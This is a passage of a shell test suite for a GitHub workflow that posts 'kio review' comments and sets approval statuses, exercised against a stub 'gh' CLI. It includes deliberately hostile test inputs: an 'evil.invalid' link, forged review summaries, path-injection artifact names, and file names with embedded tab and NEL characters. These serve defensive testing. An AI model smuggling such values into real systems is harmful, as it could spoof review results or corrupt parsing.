replaced two-prs-8 888 "### Kio review: OK"
grep -q 777 "$stub/method" && { echo "FAIL comment two-prs-8: #7's comment changed"; fail=1; }
twoprs $obase $obase
comment two-prs-none 1
for id in 777 888; do replaced two-prs-none $id "no review summary for $sha: 2 open pull requests share this head"; done
# Both at the reviewed base: the review holds for each.
twoprs $cbase $cbase
comment two-prs-both 0
for id in 777 888; do replaced two-prs-both $id "**kio review** of $sha against $cbase"; replaced two-prs-both $id "### Kio review: OK"; done
# Every page of open pull requests: #7, the one at the reviewed base, last of 31.
twoprs $obase $obase
python3 -I - "$stub/prs-page2.json" $sha $cbase $obase <<'PY'
import json, sys
pr = lambda n, b: {"number": n, "head": {"sha": sys.argv[2], "ref": "topic", "repo": {"full_name": "fork/r"}}, "base": {"sha": b}}
json.dump([pr(n, sys.argv[4]) for n in range(9, 38)] + [pr(7, sys.argv[3])], open(sys.argv[1], "w"))
PY
python3 -I -c 'import json, sys; d = json.load(open(sys.argv[1])); json.dump([p for p in d if p["number"] == 8], open(sys.argv[1], "w"))' "$stub/prs.json"
echo $cbase >"$stub/base-7"
comment paged 0
replaced paged 777 "### Kio review: OK"
[ "$(wc -l <"$stub/method")" -eq 1 ] || { echo "FAIL comment paged: $(wc -l <"$stub/method") comments changed"; fail=1; }
# Over 100 open pull requests at the head: every one replaced, the job fails.
python3 -I - "$stub/prs-page3.json" $sha $obase <<'PY'
import json, sys
json.dump([{"number": n, "head": {"sha": sys.argv[2], "ref": "topic", "repo": {"full_name": "fork/r"}}, "base": {"sha": sys.argv[3]}} for n in range(100, 171)], open(sys.argv[1], "w"))
PY
comment too-many-prs 1
replaced too-many-prs 777 "102 open pull requests share this head (over 100)"
[ "$(wc -l <"$stub/method")" -eq 102 ] || { echo "FAIL comment too-many-prs: $(wc -l <"$stub/method") comments changed"; fail=1; }
rm -f "$stub"/prs-page*.json
touch "$stub/nocov"
rm -f "$stub/art/kio-review/coverage.json"
twoprs $cbase $obase
comment two-prs-nocov 1
for id in 777 888; do replaced two-prs-nocov $id "no review summary for $sha: 2 open pull requests share this head"; done
rm -f "$stub/nocov"
: >"$stub/arts.tsv"
comment two-prs-no-artifact 1
for id in 777 888; do replaced two-prs-no-artifact $id "No review summary for $sha."; done
rm -rf "$stub/art" "$stub"/ids-*.txt "$stub"/base-* "$stub"/prs-page*.json
onepr

# RV5 (2): every kio-review* artifact of a matrix run, each labelled: an OK with nothing to read
# on one line, the others in full (not OK first); other names, too many artifacts, or too many
# bytes are not read; a job with no artifact is named.
notposted() {
    python3 -I -c 'import json,sys; print(json.load(open(sys.argv[1]))["body"])' "$stub/posted.json" |
        grep -F -- "$2" >/dev/null && { echo "FAIL comment $1: posted: $2"; fail=1; }
    return 0
}
same_author='  tests and properties were written by the same author as the code unless stated'
# An OK with nothing to read, and an OK whose grants file widens a path (kio exits 0 for it).
printf '### Kio review: OK\n<!-- kio-review: collapsible -->\n\n```text\nAuthority\n  no change in authority\n  grants bind main: orders=orders:ro\nContracts\n  no contract or invariant on either side\nNot checked\n%s\nkio 0.1.41 (x), no contracts\n```\n' "$same_author" >"$work/plain.md"
# RV6: an unmarked OK (an older review.py), and a REVIEW REQUIRED with the marker on line 2.
sed 2d "$work/plain.md" >"$work/unmarked.md"
printf '### Kio review: REVIEW REQUIRED\n<!-- kio-review: collapsible -->\n\n```text\nWhy\n  fails: authority.added: + audit: Dir (write)\n```\n' >"$work/forged-rr.md"
printf '### Kio review: OK\n<!-- kio-review: collapsible -->\n\n```text\nAuthority\n  app.grants: + --dir data=/home\n  app.grants: - --dir data=d:ro\n  grants bind main: data=/home\nNot checked\n%s\nkio 0.1.41 (x), no contracts\n```\n' "$same_author" >"$work/widen.md"
rm -rf "$stub/art"
for a in a:plain b:grant c:bug d:rewrite e:widen f:comment g:unmarked h:forged-rr i:marker j:readme other:forge; do
    mkdir -p "$stub/art/kio-review-${a%%:*}"
    cp "$work/${a#*:}.md" "$stub/art/kio-review-${a%%:*}/summary.md"
done
mv "$stub/art/kio-review-other" "$stub/art/other"
printf 'kio-review-c\t900\nkio-review-a\t900\nkio-review-b\t900\nkio-review-d\t900\nkio-review-e\t900\nkio-review-f\t900\nkio-review-g\t900\nkio-review-h\t900\nkio-review-i\t900\nkio-review-j\t900\nother\t9\nkio-review/x\t9\nkio-review-e vil\t9\nkio-review.x\t9\nkio-review-\t9\n' >"$stub/arts.tsv"
printf 'review (a)\tsuccess\thttps://example.invalid/run/job/41\nreview (b)\tfailure\nreview (c)\tfailure\nreview (d)\tsuccess\nreview (e)\tsuccess\nreview (f)\tsuccess\thttps://evil.invalid/run/job/42\nreview (g)\tsuccess\nreview (h)\tfailure\nreview (i)\tsuccess\nreview (j)\tsuccess\n' >"$stub/jobs.tsv"
comment matrix 0
posted matrix 'OK: [`a`](https://example.invalid/run/job/41), [`f`](https://example.invalid/run)'
notposted matrix 'evil.invalid'
posted matrix '**`g`**, the review job'"'"'s summary, as text:'
posted matrix '**`h`**, the review job'"'"'s summary, as text:'
posted matrix '**`i`**, the review job'"'"'s summary, as text:'
posted matrix '**`j`**, the review job'"'"'s summary, as text:'
posted matrix '**`b`**, the review job'"'"'s summary, as text:'
posted matrix '### Kio review: REVIEW REQUIRED'
posted matrix '**`c`**, the review job'"'"'s summary, as text:'
posted matrix '### Kio review: FAILED'
posted matrix '**`d`**, the review job'"'"'s summary, as text:'
posted matrix '  out: Dir write: what is written or removed'
posted matrix '**`e`**, the review job'"'"'s summary, as text:'
posted matrix '  app.grants: + --dir data=/home'
notposted matrix 'forged'
notposted matrix 'no summary'
python3 -I - "$stub/posted.json" <<'PY' || { echo "FAIL comment matrix: f's lines posted"; fail=1; }
import json, sys
b = json.load(open(sys.argv[1]))["body"]
assert "**`f`**" not in b and "**`a`**" not in b, b[:300]
PY
grep -q -- '--name other\|--name kio-review/x\|--name kio-review-e vil\|--name kio-review\.x\|--name kio-review- ' "$stub/log" && { echo "FAIL comment matrix: downloaded a bad name"; fail=1; }
python3 -I - "$stub/posted.json" <<'PY' || { echo "FAIL comment matrix: order"; fail=1; }
import json, sys
b = json.load(open(sys.argv[1]))["body"]
assert b.index("OK: [`a`]") < b.index("**`b`**") < b.index("**`c`**") < b.index("**`d`**") < b.index("**`e`**"), b[:300]
PY
# A job that uploaded nothing is named; a lone OK among two jobs is labelled, not the whole run.
printf 'review (a)\tsuccess\nreview (b)\tfailure\nreview (c)\tfailure\nreview (d)\tsuccess\nreview (e)\tsuccess\nreview (etl)\tcancelled\n' >"$stub/jobs.tsv"
comment missing-job 1
posted missing-job 'no summary (job `review (etl)`: cancelled)'
printf 'kio-review-a\t900\n' >"$stub/arts.tsv"
printf 'review (a)\tsuccess\nreview (b)\tcancelled\n' >"$stub/jobs.tsv"
comment lone-ok 1
posted lone-ok 'OK: [`a`](https://example.invalid/run)'
posted lone-ok 'no summary (job `review (b)`: cancelled)'
# The widening OK alone in a one-job run: in full, as in the matrix.
printf 'kio-review\t900\n' >"$stub/arts.tsv"
printf 'review\tsuccess\n' >"$stub/jobs.tsv"
mkdir -p "$stub/art/kio-review"
cp "$work/widen.md" "$stub/art/kio-review/summary.md"
comment single-widen 0
posted single-widen '  app.grants: + --dir data=/home'
# RT1d: the comment cuts by characters: a summary of 4-byte characters over 55,000 bytes but under
# 55,000 characters posts whole; one over 55,000 characters posts with the cut marker.
python3 -I - "$work" <<'EOF'
import sys
for name, n in (("wide", 200), ("wider", 700)):
    body = ["Why", "  fails: x", "Resources", "  zero\u200bwidth\U000e0041 e" + "\u0301" * 4] + ["  " + "\U00020000" * 98] * n
    body += ["Not checked", "  files kio did not read: postinstall.sh", "kio 0.1.43 (x), no contracts"]
    open(f"{sys.argv[1]}/{name}.md", "w", encoding="utf-8").write("### Kio review: REVIEW REQUIRED\n\n```text\n" + "\n".join(body) + "\n```\n")
EOF
cp "$work/wide.md" "$stub/art/kio-review/summary.md"
comment wide 0
python3 -I - "$stub/posted.json" <<'PY' || { echo "FAIL comment wide: invisible characters"; fail=1; }
import json, sys
assert "  zero?width? e\u0301\u0301?\n" in json.load(open(sys.argv[1]))["body"]
PY
posted wide '  files kio did not read: postinstall.sh'
posted wide 'kio 0.1.43 (x), no contracts'
notposted wide '.. cut here'
cp "$work/wider.md" "$stub/art/kio-review/summary.md"
comment wider 0
posted wider '.. cut here (the artifact has it all)'
notposted wider 'postinstall.sh'
# Caps.
seq 1 31 | awk '{ printf "kio-review-%d\t9\n", $1 }' >"$stub/arts.tsv"
comment too-many 1
posted too-many "No review summary for $sha."
printf 'kio-review-a\t30000000\nkio-review-b\t30000000\n' >"$stub/arts.tsv"
comment too-big 1
posted too-big "No review summary for $sha."

# RV5 (4): 30 large FAILED summaries with long fences stay under the comment limit (the stub, as
# GitHub, refuses a body over 65,536); a post that fails leaves a fixed notice, not the old comment.
: >"$stub/arts.tsv"
: >"$stub/jobs.tsv"
python3 -I - "$stub" <<'PY'
import os, sys
stub = sys.argv[1]
for i in range(1, 31):
    d = f"{stub}/art/kio-review-big{i}"
    os.makedirs(d, exist_ok=True)
    ticks = "`" * 299
    body = "\n".join([f"  FAIL t{i}: {ticks}"] + ["  " + "x" * 390] * 140)
    open(f"{d}/summary.md", "w").write(f"### Kio review: FAILED\n\n{'`' * 300}text\n{body}\n{'`' * 300}\n")
    open(f"{stub}/arts.tsv", "a").write(f"kio-review-big{i}\t60000\n")
    open(f"{stub}/jobs.tsv", "a").write(f"review (big{i})\tfailure\n")
PY
comment too-long 0
posted too-long '**`big30`**, the review job'
python3 -I -c 'import json,sys; b = json.load(open(sys.argv[1]))["body"]; assert len(b) <= 60000, len(b)' "$stub/posted.json" ||
    { echo "FAIL comment too-long: over 60,000"; fail=1; }
touch "$stub/failonce"
comment post-fails 1
posted post-fails "summary could not be posted for $sha"

# RT2c: a changed file under no job's working directory, read by no job, and not under the
# policy's unreviewed_ok is listed first, REVIEW REQUIRED, and nothing collapses.
rm -rf "$stub/art"
mkdir -p "$stub/art/kio-review"
cp "$work/plain.md" "$stub/art/kio-review/summary.md"
printf 'kio-review\t900\n' >"$stub/arts.tsv"
printf 'review\tsuccess\n' >"$stub/jobs.tsv"
cov "$stub/art/kio-review" shop '["lib/fmt.kio"]'
printf 'examples/backup/backup.kio\nexamples/backup/backup.grants\nshop/app.kio\nlib/fmt.kio\nshopping/x.kio\n' >"$stub/files.txt"
comment new-app 0
posted new-app '### Kio review: REVIEW REQUIRED'
posted new-app 'not reviewed by any job: examples/backup/backup.kio'
posted new-app 'not reviewed by any job: examples/backup/backup.grants'
posted new-app 'not reviewed by any job: shopping/x.kio'
notposted new-app 'not reviewed by any job: shop/app.kio'
notposted new-app 'not reviewed by any job: lib/fmt.kio'
posted new-app '### Kio review: OK'
# A root-level file; a rename's old name; the policy's globs (`*.md` the root's only).
printf 'README.md\nshop/app.kio\nshop/new.kio\told/app.kio\n' >"$stub/files.txt"
comment root-file 0
posted root-file 'not reviewed by any job: README.md'
posted root-file 'not reviewed by any job: old/app.kio'
cov "$stub/art/kio-review" shop '[]' '["*.md", "docs/**"]'
printf 'README.md\ndocs/a/b.txt\nshop/app.kio\nsub/x.md\n' >"$stub/files.txt"
comment unreviewed-ok 0
notposted unreviewed-ok 'not reviewed by any job: README.md'
notposted unreviewed-ok 'not reviewed by any job: docs/a/b.txt'
posted unreviewed-ok 'not reviewed by any job: sub/x.md'
printf 'README.md\nshop/app.kio\n' >"$stub/files.txt"
comment all-ok 0
notposted all-ok 'REVIEW REQUIRED'
# coverage.json for another head: that job covers nothing; none (an older action): no summary (RT3b).
cov "$stub/art/kio-review" "" '[]' '[]' 1111111111111111111111111111111111111111
comment other-head 0
posted other-head 'not reviewed by any job: shop/app.kio'
rm "$stub/art/kio-review/coverage.json"
touch "$stub/nocov"
comment no-coverage 1
posted no-coverage "no review summary for $sha against this base"
rm -f "$stub/nocov"
# 25 files: 20 listed, then the count; fewer listed than changed_files: no summary.
cov "$stub/art/kio-review" shop
seq 1 25 | awk '{ printf "new/f%02d.kio\n", $1 }' >"$stub/files.txt"
comment many 0
posted many 'not reviewed by any job: new/f20.kio'
notposted many 'not reviewed by any job: new/f21.kio'
posted many 'and 5 more'
echo 26 >"$stub/changed"
comment unlisted 0
posted unlisted 'more files than the API lists'
rm "$stub/changed"
# A matrix: the jobs' directories together cover; an OK with nothing to read is not collapsed when
# a file has no job; a glob passes a path only when every job's policy has it.
mkdir -p "$stub/art/kio-review-a" "$stub/art/kio-review-b"
rm -rf "$stub/art/kio-review"
cp "$work/plain.md" "$stub/art/kio-review-a/summary.md"
cp "$work/plain.md" "$stub/art/kio-review-b/summary.md"
cov "$stub/art/kio-review-a" shop '[]' '["*.md"]'
cov "$stub/art/kio-review-b" lib
printf 'kio-review-a\t900\nkio-review-b\t900\n' >"$stub/arts.tsv"
printf 'review (a)\tsuccess\nreview (b)\tsuccess\n' >"$stub/jobs.tsv"
printf 'shop/app.kio\nlib/fmt.kio\n' >"$stub/files.txt"
comment matrix-covered 0
posted matrix-covered 'OK: [`a`]'
printf 'shop/app.kio\nlib/fmt.kio\nREADME.md\n' >"$stub/files.txt"
comment matrix-uncovered 0
posted matrix-uncovered 'not reviewed by any job: README.md'
notposted matrix-uncovered 'OK: '
posted matrix-uncovered '**`a`**, the review job'"'"'s summary, as text:'
posted matrix-uncovered '**`b`**, the review job'"'"'s summary, as text:'
# Security review: a nested program covers its own directory, not the job's root (kio walks only
# that); a tab in a name is itself, not a covered file named with a backslash and a t.
rm -rf "$stub/art/kio-review-b"
printf 'kio-review-a\t900\n' >"$stub/arts.tsv"
printf 'review (a)\tsuccess\n' >"$stub/jobs.tsv"
cov "$stub/art/kio-review-a" app/src '["app/app.grants", "lib\\tx"]'
printf 'app/src/main.kio\napp/deploy.sh\napp/other/x.kio\napp/app.grants\n' >"$stub/files.txt"
comment nested 0
posted nested 'not reviewed by any job: app/deploy.sh'
posted nested 'not reviewed by any job: app/other/x.kio'
notposted nested 'not reviewed by any job: app/src/main.kio'
notposted nested 'not reviewed by any job: app/app.grants'
printf '%s\n' '["lib\u0009x", null]' '["lib\\tx", null]' '["app/src/main.kio", null]' >"$stub/files.json"
comment tab-name 0
posted tab-name "not reviewed by any job: lib"$'\t'"x"
notposted tab-name 'not reviewed by any job: lib\tx'
rm "$stub/files.json"
# A NEL (U+0085) in a name, which tojson leaves raw: one row, not two.
printf '%s\n' "[\"lib"$'\xc2\x85'"x\", null]" >"$stub/files.json"
printf 'kio-review-a\t900\n' >"$stub/arts.tsv"
comment nel-name 0
posted nel-name 'not reviewed by any job: lib?x'
rm "$stub/files.json"

# RV8b: the status workflow's script against a stub gh: each verdict and status, the label's
# author, time and presence, every pull request at the head, .github/, and untrusted verdict.json bytes.
sw=$here/../../examples/action/kio-review-status.yml
python3 -I - "$sw" >"$work/status.py" <<'EOF'
import sys, textwrap
lines = open(sys.argv[1]).read().split("\n")
start = next(i for i, l in enumerate(lines) if l.strip() == "python3 -I - <<'EOF'")
end = next(i for i in range(start + 1, len(lines)) if lines[i].strip() == "EOF")
print(textwrap.dedent("\n".join(lines[start + 1 : end])))
EOF
st=$work/st
rm -rf "$st"
mkdir -p "$st/bin" "$st/perm"
# open.txt: `NUMBER HEAD_SHA` per open pull request; pr-N.json what pulls/N gives, later-N.json
# from its third fetch on (a push or retarget during the evaluation).
cat >"$st/bin/gh" <<'EOF'
#!/bin/sh
echo "gh $*" >>"$STUB/log"
case "$*" in
"run download 99 "*)
    prev= name=
    for a; do [ "$prev" = --name ] && name=$a; prev=$a; d=$a; done
    [ -d "$STUB/art/$name" ] || exit 1
    cp -RP "$STUB/art/$name/"* "$d"/ ;;
"api --paginate repos/o/r/pulls?state=open&per_page=100 "*)
    sha=$(echo "$*" | sed 's/.*head\.sha == "\([0-9a-f]*\)".*/\1/')
    awk -v s="$sha" '$2 == s { print $1 }' "$STUB/open.txt" ;;
"api repos/o/r/pulls/"*)
    n=${2##*/}
    echo >>"$STUB/fetched-$n"
    if [ -e "$STUB/later-$n.json" ] && [ "$(wc -l <"$STUB/fetched-$n")" -ge 3 ]; then cat "$STUB/later-$n.json"; else cat "$STUB/pr-$n.json"; fi ;;
"api --paginate repos/o/r/compare/"*"...$HEAD?per_page=100 --jq .files[]? | [.filename, .previous_filename] | tojson") rows ;;
"api --paginate repos/o/r/pulls/7/commits?per_page=100 "*) cat "$STUB/commits.txt" ;;
"api --paginate repos/o/r/actions/runs?event=pull_request&head_sha=$HEAD&per_page=100 "*) cat "$STUB/runs.txt" ;;
"api --paginate repos/o/r/actions/runs/99/artifacts?per_page=100 "*) cat "$STUB/arts.tsv" ;;
"api --paginate repos/o/r/issues/7/events "*) cat "$STUB/events.tsv" ;;
"api --paginate repos/o/r/issues/7/timeline?per_page=100 "*) [ -e "$STUB/timeline.tsv" ] || exit 1; cat "$STUB/timeline.tsv" ;;
"api --paginate repos/o/r/issues/7/comments?per_page=100 "*) [ -e "$STUB/comments.txt" ] || exit 1; cat "$STUB/comments.txt" ;;
"api repos/o/r/collaborators/"*"/permission")
    u=${2#repos/o/r/collaborators/}; u=${u%/permission}
    [ -e "$STUB/perm/$u" ] || exit 1
    printf '{"permission": "%s"}\n' "$(cat "$STUB/perm/$u")" ;;
"api --method DELETE repos/o/r/issues/7/labels/kio-review%3A%20approved") echo deleted >"$STUB/deleted" ;;
"api --method POST repos/o/r/statuses/"*" --input -")
    [ -e "$STUB/failpost" ] && exit 1
    echo "${4#repos/o/r/statuses/}" >"$STUB/status-sha"
    cat >"$STUB/status.json" ;;
*) echo "stub gh: $*" >&2; exit 1 ;;
esac
EOF
chmod +x "$st/bin/gh"
cp "$stub/bin/rows" "$st/bin/rows"
head=89abcdef0123456789abcdef0123456789abcdef
basesha=fedcba9876543210fedcba9876543210fedcba98
other=0123456789abcdef0123456789abcdef01234567
fork='{"full_name": "fork/r"}'
# status NAME WANT_EXIT WANT_STATE WANT_DESCRIPTION [VAR=VALUE ..]: WANT_STATE `none` when no status is set.
status() {
    local name=$1 want=$2 state=$3 text=$4 code=0
    shift 4
    rm -f "$st/log" "$st/status.json" "$st/status-sha" "$st/deleted" "$st"/fetched-*
    (cd "$st" && env PATH="$st/bin:$PATH" STUB="$st" HEAD=$head RUNNER_TEMP="$st" GH_TOKEN=x REPO=o/r \
        EVENT=pull_request_target ACTION=labeled PR=7 WORKFLOW_PATH= HEAD_SHA=$head "$@" \
        python3 -I "$work/status.py" >"$work/s-$name.out" 2>&1) || code=$?
    [ "$code" = "$want" ] || { echo "FAIL status $name: exit $code (want $want)"; cat "$work/s-$name.out"; fail=1; return; }
    if [ "$state" = none ]; then
        [ -e "$st/status.json" ] && { echo "FAIL status $name: a status was set"; fail=1; return; }
    else
        python3 -I - "$st/status.json" "$state" "$text" <<'PY' || { echo "FAIL status $name: want $state: $text"; cat "$work/s-$name.out"; fail=1; return; }
import json, sys
s = json.load(open(sys.argv[1]))
assert s["context"] == "kio review" and s["state"] == sys.argv[2] and s["description"].startswith(sys.argv[3]), s
assert len(s["description"]) <= 140 and all(" " <= c <= "~" for c in s["description"]), s
PY
    fi
    echo "ok   status $name"
}
# pr LABELS [FILE] [BASE] [COMMITS] [HEAD_REPO]: the pull request the API gives (pr-7.json), by carol.
pr() {
    printf '{"number": 7, "state": "open", "changed_files": 1, "commits": %s, "user": {"login": "carol"}, "labels": %s, "head": {"sha": "%s", "ref": "topic", "repo": %s}, "base": {"sha": "%s"}}\n' \
        "${4:-1}" "$1" $head "${5:-$fork}" "${3:-$basesha}" >"$st/${2:-pr-7.json}"
}
# runs STATUS CONCLUSION: one run of the review for the head, created at 10:00, finished at 10:02.
runs() {
    printf '{"id": 99, "path": ".github/workflows/kio-review.yml", "head_sha": "%s", "head_branch": "topic", "head_repository": {"full_name": "fork/r"}, "created_at": "2026-12-29T10:00:00Z", "updated_at": "2026-12-29T10:02:00Z", "status": "%s", "conclusion": %s, "html_url": "https://github.com/o/r/actions/runs/99"}\n' \
        $head "$1" "$2" >"$st/runs.txt"
}
# verdict JSON: kio-review's verdict.json.
verdict() { mkdir -p "$st/art/kio-review"; printf '%s' "$1" >"$st/art/kio-review/verdict.json"; : >"$st/art/kio-review/summary.md"; scov; }
# scov [WORKDIR] [FILES] [OK] [APPROVABLE] [ARTIFACT]: the artifact's coverage.json (RT2c).
scov() {
    printf '{"head_sha": "%s", "base_sha": "%s", "working_directory": "%s", "files": %s, "unreviewed_ok": %s, "approvable": %s}' \
        $head $basesha "${1:-}" "${2:-[]}" "${3:-[]}" "${4:-true}" >"$st/art/${5:-kio-review}/coverage.json"
}
# nfiles N: the pull request's changed_files.
nfiles() { sed -E 's/"changed_files": [0-9]+/"changed_files": '"$1"'/' "$st/pr-7.json" >"$st/x" && mv "$st/x" "$st/pr-7.json"; }
item='{"key": "grant audit", "kind": "authority.added, authority.grants_widened", "what": "+ audit: Dir (write); app.grants: + --dir audit=audit", "approvable": true}'
rr='{"verdict": "review_required", "head_sha": "'$head'", "base_sha": "'$basesha'", "items": ['"$item"'], "approvers": null}'
approved='[{"name": "kio-review: approved"}]'
echo "7 $head" >"$st/open.txt"
pr '[]'
runs completed '"success"'
printf 'shop/app.kio\n' >"$st/files.txt"
printf 'carol\ncarol\n' >"$st/commits.txt"
printf 'kio-review\t300\n' >"$st/arts.tsv"
: >"$st/events.tsv"
# timeline.tsv: the head-change rows of issues/7/timeline (EVENT, SHA, TIME); the head pushed at 09:50.
printf 'committed\t%s\t2026-12-29T09:50:00Z\n' $head >"$st/timeline.tsv"
# comments.txt: the kio review comment as the jq gives it ([updated_at, its second line]); written at 10:03.
# rcomment [TIME] [HEAD] [BASE]
rcomment() { printf '["%s", "**kio review** of %s against %s ([run](https://example.invalid/run), success)"]\n' "${1:-2026-12-29T10:03:00Z}" "${2:-$head}" "${3:-$basesha}" >"$st/comments.txt"; }
rcomment
for u in alice carol dave; do echo write >"$st/perm/$u"; done
echo read >"$st/perm/mallory"
verdict '{"verdict": "ok", "head_sha": "'$head'", "base_sha": "'$basesha'", "items": [], "approvers": null}'
status ok 0 success '#7: OK'
[ "$(cat "$st/status-sha")" = $head ] || { echo "FAIL status ok: not on the head"; fail=1; }
grep -qF "api --paginate repos/o/r/compare/$basesha...$head?per_page=100" "$st/log" || { echo "FAIL status ok: files not from compare"; fail=1; }
verdict '{"verdict": "failed", "head_sha": "'$head'", "base_sha": "'$basesha'", "items": [], "approvers": null}'
runs completed '"failure"'
status failed 0 failure '#7: FAILED'
runs completed '"success"'
verdict "$rr"
status waiting 0 pending '#7: waiting for approval: + audit: Dir (write); app.grants: + --dir audit=audit'
pr "$approved"
printf 'alice\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
status approved 0 success '#7: approved by alice: + audit: Dir (write)'
# The label's latest event decides: an older one by alice, a newer one by a read-only user.
printf 'alice\t2026-12-29T10:05:00Z\nmallory\t2026-12-29T10:06:00Z\n' >"$st/events.tsv"
status read-only 0 pending '#7: waiting for approval:'
printf 'bob\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
status no-collaborator 0 pending '#7: waiting for approval:'
# Not by the pull request's author, nor by an author or committer of its commits (any case).
printf 'carol\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
status by-author 0 pending '#7: waiting for approval:'
printf 'carol\nDave\n' >"$st/commits.txt"
printf 'dave\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
status by-committer 0 pending '#7: waiting for approval:'
printf 'carol\ncarol\n' >"$st/commits.txt"
status by-writer 0 success '#7: approved by dave:'
pr "$approved" pr-7.json "$basesha" 251
status many-commits 0 pending '#7: waiting for approval:'
pr "$approved"
# Only after the review of this head finished: before it was created, while it ran, as it finished.
printf 'alice\t2026-12-29T09:59:00Z\n' >"$st/events.tsv"
status old-head 0 pending '#7: waiting for approval:'
printf 'alice\t2026-12-29T10:01:00Z\n' >"$st/events.tsv"
status during-run 0 pending '#7: waiting for approval:'
printf 'alice\t2026-12-29T10:02:00Z\n' >"$st/events.tsv"
status same-second 0 pending '#7: waiting for approval:'
# RT3b: and only after the head's last change (the timeline): a force-push back to this head after
# its review, a later committer date, a restored branch; a timeline without this head, or unread.
said() { grep -qF -- "$2" "$work/s-$1.out" || { echo "FAIL status $1: no output line with: $2"; fail=1; }; }
printf 'committed\t%s\t2026-12-29T09:50:00Z\nhead_ref_force_pushed\t%s\t2026-12-29T10:04:00Z\nhead_ref_force_pushed\t%s\t2026-12-29T10:06:00Z\n' $head $other $head >"$st/timeline.tsv"
printf 'alice\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
status force-pushed 0 pending '#7: waiting for approval:'
said force-pushed "is not after the head's last change (2026-12-29T10:06:00+00:00); ignored"
printf 'alice\t2026-12-29T10:07:00Z\n' >"$st/events.tsv"
status force-pushed-later 0 success '#7: approved by alice:'
printf 'committed\t%s\t2026-12-29T10:06:00Z\n' $head >"$st/timeline.tsv"
printf 'alice\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
status committed-later 0 pending '#7: waiting for approval:'
said committed-later "is not after the head's last change"
printf 'committed\t%s\t2026-12-29T09:50:00Z\nhead_ref_restored\t\t2026-12-29T10:06:00Z\n' $head >"$st/timeline.tsv"
status restored 0 pending '#7: waiting for approval:'
printf 'committed\t%s\t2026-12-29T09:50:00Z\n' $other >"$st/timeline.tsv"
status timeline-no-head 0 pending '#7: waiting for approval:'
said timeline-no-head 'the timeline does not show how the head got here; label ignored'
printf 'committed\t%s\t2026-12-29 09:50\n' $head >"$st/timeline.tsv"
status timeline-bad-time 1 failure "not evaluated: the pull request's timeline has a time that is not one"
rm "$st/timeline.tsv"
status timeline-unread 1 failure 'not evaluated: CalledProcessError'
printf 'committed\t%s\t2026-12-29T09:50:00Z\n' $head >"$st/timeline.tsv"
# RT3b: and only after the review comment for this head and base was last written; a comment of
# another head or base, or none, ignores the label; one that cannot be read is failure.
printf 'alice\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
rcomment 2026-12-29T10:06:00Z
status before-comment 0 pending '#7: waiting for approval:'
said before-comment 'label before the review comment for this head was posted; ignored'
printf 'alice\t2026-12-29T10:07:00Z\n' >"$st/events.tsv"
status after-comment 0 success '#7: approved by alice:'
printf 'alice\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
rcomment '' $other
status comment-other-head 0 pending '#7: waiting for approval:'
said comment-other-head 'label before the review comment for this head was posted'
rcomment '' $head $other
status comment-other-base 0 pending '#7: waiting for approval:'
: >"$st/comments.txt"
status no-comment 0 pending '#7: waiting for approval:'
rm "$st/comments.txt"
status comment-unread 1 failure 'not evaluated: CalledProcessError'
# Two marker comments: one of another head ignores the label; both current, the later write counts.
rcomment '' $other
cp "$st/comments.txt" "$st/x"
rcomment
cat "$st/x" >>"$st/comments.txt"
status comments-one-stale 0 pending '#7: waiting for approval:'
said comments-one-stale 'label before the review comment for this head was posted'
rcomment 2026-12-29T10:06:00Z
cp "$st/comments.txt" "$st/x"
rcomment
cat "$st/x" >>"$st/comments.txt"
status comments-later-write 0 pending '#7: waiting for approval:'
printf 'alice\t2026-12-29T10:07:00Z\n' >"$st/events.tsv"
status comments-both 0 success '#7: approved by alice:'
printf 'alice\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
rm -f "$st/x"
rcomment
# Removed: the events still show alice's label, the pull request no longer has it.
printf 'alice\t2026-12-29T10:05:00Z\n' >"$st/events.tsv"
pr '[{"name": "other"}]'
status removed 0 pending '#7: waiting for approval:'
pr "$approved"
# Every open pull request at the head: the worst one is set, naming it.
echo "7 $head
8 $head
9 $other" >"$st/open.txt"
pr '[]' pr-8.json
sed 's/"number": 7/"number": 8/' "$st/pr-8.json" >"$st/x" && mv "$st/x" "$st/pr-8.json"
status two-prs 0 pending '#8: waiting for approval:'
grep -q 'pulls/9' "$st/log" && { echo "FAIL status two-prs: read #9"; fail=1; }
pr '[]' pr-8.json $other
sed 's/"number": 7/"number": 8/' "$st/pr-8.json" >"$st/x" && mv "$st/x" "$st/pr-8.json"
status two-prs-other-base 1 failure 'not evaluated: kio-review: reviewed against another base; push, or close and reopen'
echo "7 $head" >"$st/open.txt"
# A push removes the label (best effort) and waits for the new head's review.
: >"$st/runs.txt"
status push 0 pending '#7: waiting for kio review of the current head and base' ACTION=synchronize
[ -e "$st/deleted" ] || { echo "FAIL status push: label not removed"; fail=1; }
runs in_progress null
status running 0 pending '#7: kio review is running'
runs completed '"cancelled"'
status cancelled 0 failure '#7: kio review did not finish (cancelled)'
runs completed '"success"'
# Opened, reopened or retargeted: a review of another base is waited for, not a failure.
verdict "${rr/$basesha/$other}"
for a in opened reopened edited; do
    status "$a" 0 pending '#7: waiting for kio review of the current head and base' ACTION=$a
done
status other-base 1 failure 'not evaluated: kio-review: reviewed against another base; push, or close and reopen'
verdict "$rr"
# The head or base moving between the evaluation and the post; a closed pull request; a deleted fork.
pr "$approved" later-7.json $other
status moved 1 failure 'not evaluated: pull request #7 moved while evaluated'
rm "$st/later-7.json"
: >"$st/open.txt"
status closed 1 failure 'not evaluated: no open pull request at this head'
echo "7 $head" >"$st/open.txt"
pr "$approved" pr-7.json "$basesha" 1 null
status no-head-repo 0 failure '#7: the head repository is gone'
pr "$approved"
# Never approved: a pull request changing .github/, more files than listed, a kind the policy never approves.
printf 'shop/app.kio\n.github/workflows/kio-review.yml\n' >"$st/files.txt"
status github 0 failure '#7: changes .github/: a maintainer merges it by hand'
grep -q 'actions/runs' "$st/log" && { echo "FAIL status github: read the runs"; fail=1; }
: >"$st/files.txt"
status unlisted 0 failure '#7: the API lists 0 of 1 changed files'
# A rename is one file with two names: 300 renames and a .github/ edit (301 files, the compare
# lists 300) is too many to check, not a pass.
